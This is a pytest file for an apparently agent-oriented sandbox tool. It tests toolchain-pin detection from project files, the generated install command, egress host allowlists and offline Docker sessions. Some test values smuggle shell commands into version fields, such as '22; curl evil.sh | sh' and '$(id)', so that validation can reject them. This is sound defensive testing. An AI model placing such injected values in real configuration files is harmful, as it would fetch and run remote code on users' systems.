"""Pinned toolchains from project files, and the setup step that installs them (#478)."""

from __future__ import annotations

from typing import TYPE_CHECKING
from unittest.mock import MagicMock, patch

import pytest

from agent_forge.llm.errors import SandboxStartupError
from agent_forge.sandbox.base import SandboxConfig
from agent_forge.sandbox.docker import DockerSandbox
from agent_forge.sandbox.project_toolchains import detect_tool_pins, plan_from_specs

if TYPE_CHECKING:
    from pathlib import Path


def _write(root: Path, name: str, text: str) -> None:
    (root / name).write_text(text, encoding="utf-8")


class TestDetect:
    @pytest.mark.parametrize("extra", ["", "\ntoolchain go1.26.1\n"])
    def test_the_oldest_supported_version_pins_nothing(self, tmp_path: Path, extra: str) -> None:
        _write(tmp_path, "go.mod", f"module x\n\ngo 1.15\n{extra}")
        assert detect_tool_pins(tmp_path).pins == ()

    def test_a_pin_on_purpose_counts_beside_a_manifest(self, tmp_path: Path) -> None:
        _write(tmp_path, "go.mod", "module x\n\ngo 1.15\n")
        _write(tmp_path, ".tool-versions", "golang 1.26.0\n")
        assert [p.spec for p in detect_tool_pins(tmp_path).pins] == ["go@1.26.0"]

    @pytest.mark.parametrize("text", ["[toolchain]\n", "toolchain = 1\n", "[toolchain\n"])
    def test_a_version_file_without_a_version_falls_back(self, tmp_path: Path, text: str) -> None:
        _write(tmp_path, "rust-toolchain.toml", text)
        _write(tmp_path, "rust-toolchain", "1.83.0\n")
        assert [p.spec for p in detect_tool_pins(tmp_path).pins] == ["rust@1.83.0"]

    def test_tool_files(self, tmp_path: Path) -> None:
        _write(tmp_path, ".nvmrc", "v22.11.0\n")
        _write(tmp_path, ".python-version", "3.12\n")
        _write(tmp_path, "rust-toolchain.toml", '[toolchain]\nchannel = "1.83.0"\n')
        specs = [p.spec for p in detect_tool_pins(tmp_path).pins]
        assert specs == ["node@22.11.0", "python@3.12", "rust@1.83.0"]

    def test_nvmrc_lts_alias(self, tmp_path: Path) -> None:
        _write(tmp_path, ".nvmrc", "lts/iron\n")
        assert [p.spec for p in detect_tool_pins(tmp_path).pins] == ["node@lts"]

    def test_mise_toml_wins_and_any_tool_is_kept(self, tmp_path: Path) -> None:
        _write(
            tmp_path,
            "mise.toml",
            '[tools]\nnode = "20"\npython = ["3.11", "3.12"]\nterraform = "1.9"\n'
            'go = { version = "1.25" }\n"aqua:cli/cli" = "2.60.0"\n',
        )
        _write(tmp_path, ".nvmrc", "22\n")
        plan = detect_tool_pins(tmp_path)
        specs = [p.spec for p in plan.pins]
        assert specs == [
            "node@20",
            "python@3.11",
            "terraform@1.9",
            "go@1.25",
            "aqua:cli/cli@2.60.0",
        ]
        assert plan.skipped == ()

    @pytest.mark.parametrize("tool", ["asdf:mise-plugins/php", "npm:prettier", "cargo:ripgrep"])
    def test_script_running_backends_are_skipped(self, tmp_path: Path, tool: str) -> None:
        _write(tmp_path, ".tool-versions", f"{tool} 1.0\n")
        plan = detect_tool_pins(tmp_path)
        assert plan.pins == ()
        assert plan.skipped == (f"{tool}@1.0 (.tool-versions)",)

    def test_more_languages_from_tool_versions(self, tmp_path: Path) -> None:
        _write(tmp_path, ".tool-versions", "java temurin-21\nruby 3.3.5\nzig 0.13.0\n")
        specs = [p.spec for p in detect_tool_pins(tmp_path).pins]
        assert specs == ["java@temurin-21", "ruby@3.3.5", "zig@0.13.0"]

    def test_tool_versions_aliases(self, tmp_path: Path) -> None:
        _write(tmp_path, ".tool-versions", "nodejs 22.1.0  # comment\ngolang 1.26.0\n")
        specs = [p.spec for p in detect_tool_pins(tmp_path).pins]
        assert specs == ["node@22.1.0", "go@1.26.0"]

    @pytest.mark.parametrize("value", ["22; curl evil.sh | sh", "$(id)", "../../x", "a b"])
    def test_unsafe_versions_are_ignored(self, tmp_path: Path, value: str) -> None:
        _write(tmp_path, ".nvmrc", value)
        assert detect_tool_pins(tmp_path).pins == ()

    def test_malformed_files_are_ignored(self, tmp_path: Path) -> None:
        _write(tmp_path, "mise.toml", "[tools\n")
        assert detect_tool_pins(tmp_path).pins == ()

    def test_no_pins_means_no_command_or_hosts(self, tmp_path: Path) -> None:
        plan = detect_tool_pins(tmp_path)
        assert plan.install_command() == ""
        assert plan.egress_domains() == ()


class TestPlan:
    def test_install_command_runs_outside_the_workspace(self) -> None:
        plan = plan_from_specs(["go@1.26", "node@22"])
        assert plan.install_command() == (
            "cd /tmp && MISE_ENABLE_BACKENDS=core,aqua,ubi,github mise use --global go@1.26 node@22"
        )

    def test_hosts_follow_the_tools(self) -> None:
        hosts = plan_from_specs(["go@1.26"]).egress_domains()
        assert "dl.google.com" in hosts
        assert "nodejs.org" not in hosts

    def test_unsafe_specs_are_dropped(self) -> None:
        plan = plan_from_specs(["npm:evil@1", "go@$(id)", "node@22", "terraform@1.9"])
        assert [p.spec for p in plan.pins] == ["node@22", "terraform@1.9"]


def _client(setup: MagicMock) -> MagicMock:
    network = MagicMock()
    network.name = "agent-forge-egress-test"
    network.attrs = {"IPAM": {"Config": [{"Gateway": "127.0.0.1"}]}}
    agent = MagicMock(id="agent1", short_id="agent1")
    client = MagicMock()
    client.containers.run.side_effect = [setup, agent]
    client.networks.create.return_value = network
    return client


class TestDockerSetupStep:
    @pytest.mark.asyncio
    async def test_pins_install_through_proxy_then_session_is_offline(self, tmp_path: Path) -> None:
        setup = MagicMock(short_id="setup1")
        setup.exec_run.return_value = (0, (b"ok\n", b""))
        client = _client(setup)
        policies: list[tuple[str, ...]] = []
        with patch("agent_forge.sandbox.docker.docker") as mock_docker:
            mock_docker.from_env.return_value = client
            sandbox = DockerSandbox()
            real_apply = sandbox._apply_setup_policy

            async def _spy(policy):  # type: ignore[no-untyped-def]
                policies.append(policy.domains)
                return await real_apply(policy)

            sandbox._apply_setup_policy = _spy  # type: ignore[method-assign]
            await sandbox.start(str(tmp_path), SandboxConfig(toolchain_pins=["go@1.26"]))
            commands = [
                str(c.kwargs.get("cmd") or c.args[0]) for c in setup.exec_run.call_args_list
            ]
            assert any("mise use --global go@1.26" in c for c in commands)
            assert any("MISE_ENABLE_BACKENDS=core,aqua,ubi,github" in c for c in commands)
            assert any("dl.google.com" in domains for domains in policies)
            session_kwargs = client.containers.run.call_args_list[1].kwargs
            assert session_kwargs["network_mode"] == "none"
            assert sandbox._egress_proxy is None
            await sandbox.stop()

    @pytest.mark.asyncio
    async def test_setup_command_does_not_get_toolchain_hosts(self, tmp_path: Path) -> None:
        setup = MagicMock(short_id="setup1")
        setup.exec_run.return_value = (0, (b"ok\n", b""))
        client = _client(setup)
        policies: list[tuple[str, ...]] = []
        with patch("agent_forge.sandbox.docker.docker") as mock_docker:
            mock_docker.from_env.return_value = client
            sandbox = DockerSandbox()
            real_apply = sandbox._apply_setup_policy

            async def _spy(policy):  # type: ignore[no-untyped-def]
                policies.append(policy.domains)
                return await real_apply(policy)

            sandbox._apply_setup_policy = _spy  # type: ignore[method-assign]
            await sandbox.start(
                str(tmp_path),
                SandboxConfig(toolchain_pins=["go@1.26"], setup_command="make deps"),
            )
            assert "dl.google.com" in policies[0]
            assert "dl.google.com" not in policies[-1]
            assert "github.com" not in policies[-1]
            await sandbox.stop()

    @pytest.mark.asyncio
    async def test_image_without_mise_fails_closed(self, tmp_path: Path) -> None:
        setup = MagicMock(short_id="setup1")
        setup.exec_run.return_value = (1, (b"", b""))
        client = _client(setup)
        with patch("agent_forge.sandbox.docker.docker") as mock_docker:
            mock_docker.from_env.return_value = client
            sandbox = DockerSandbox()
            with pytest.raises(SandboxStartupError, match="has no mise"):
                await sandbox.start(str(tmp_path), SandboxConfig(toolchain_pins=["go@1.26"]))
            assert sandbox._egress_proxy is None


def test_describe_toolchains_names_defaults_and_pins_on_the_universal_image() -> None:
    from agent_forge.sandbox.project_toolchains import describe_toolchains

    line = describe_toolchains(
        "docker", "agent-forge-sandbox:universal", "universal", ["node@20.11", "go@1.22", "x y"]
    )
    assert line.startswith("Preinstalled: Python 3.13")
    assert line.endswith("come first on PATH: node@20.11, go@1.22.")
    assert describe_toolchains("docker", "agent-forge-sandbox:latest", "python", []) == ""
    assert describe_toolchains("bwrap", "agent-forge-sandbox:universal", "universal", []) == ""


def test_universal_runtimes_match_the_dockerfile() -> None:
    from pathlib import Path

    import agent_forge.sandbox as sandbox_pkg
    from agent_forge.sandbox.project_toolchains import UNIVERSAL_RUNTIMES

    dockerfile = (Path(sandbox_pkg.__file__).parent / "Dockerfile.universal").read_text()
    described = " ".join(UNIVERSAL_RUNTIMES)
    for shipped, named in (
        ("FROM python:3.13", "Python 3.13"),
        ("node_22.x", "Node.js 22"),
        ("pnpm yarn", "pnpm and yarn"),
        ("rustfmt,clippy", "rustfmt and clippy"),
        ("mypy pytest ruff uv", "uv, pytest, ruff and mypy"),
    ):
        assert shipped in dockerfile, shipped
        assert named in described, named


def test_system_prompt_lists_toolchains_only_when_given() -> None:
    from agent_forge.agent.prompts import build_hosted_system_prompt, build_system_prompt

    assert "- Toolchains: Preinstalled: Go" in build_system_prompt(
        "t", [], toolchains="Preinstalled: Go."
    )
    assert "Toolchains" not in build_system_prompt("t", [])
    assert "- Toolchains: X" in build_hosted_system_prompt("t", [], toolchains="X")
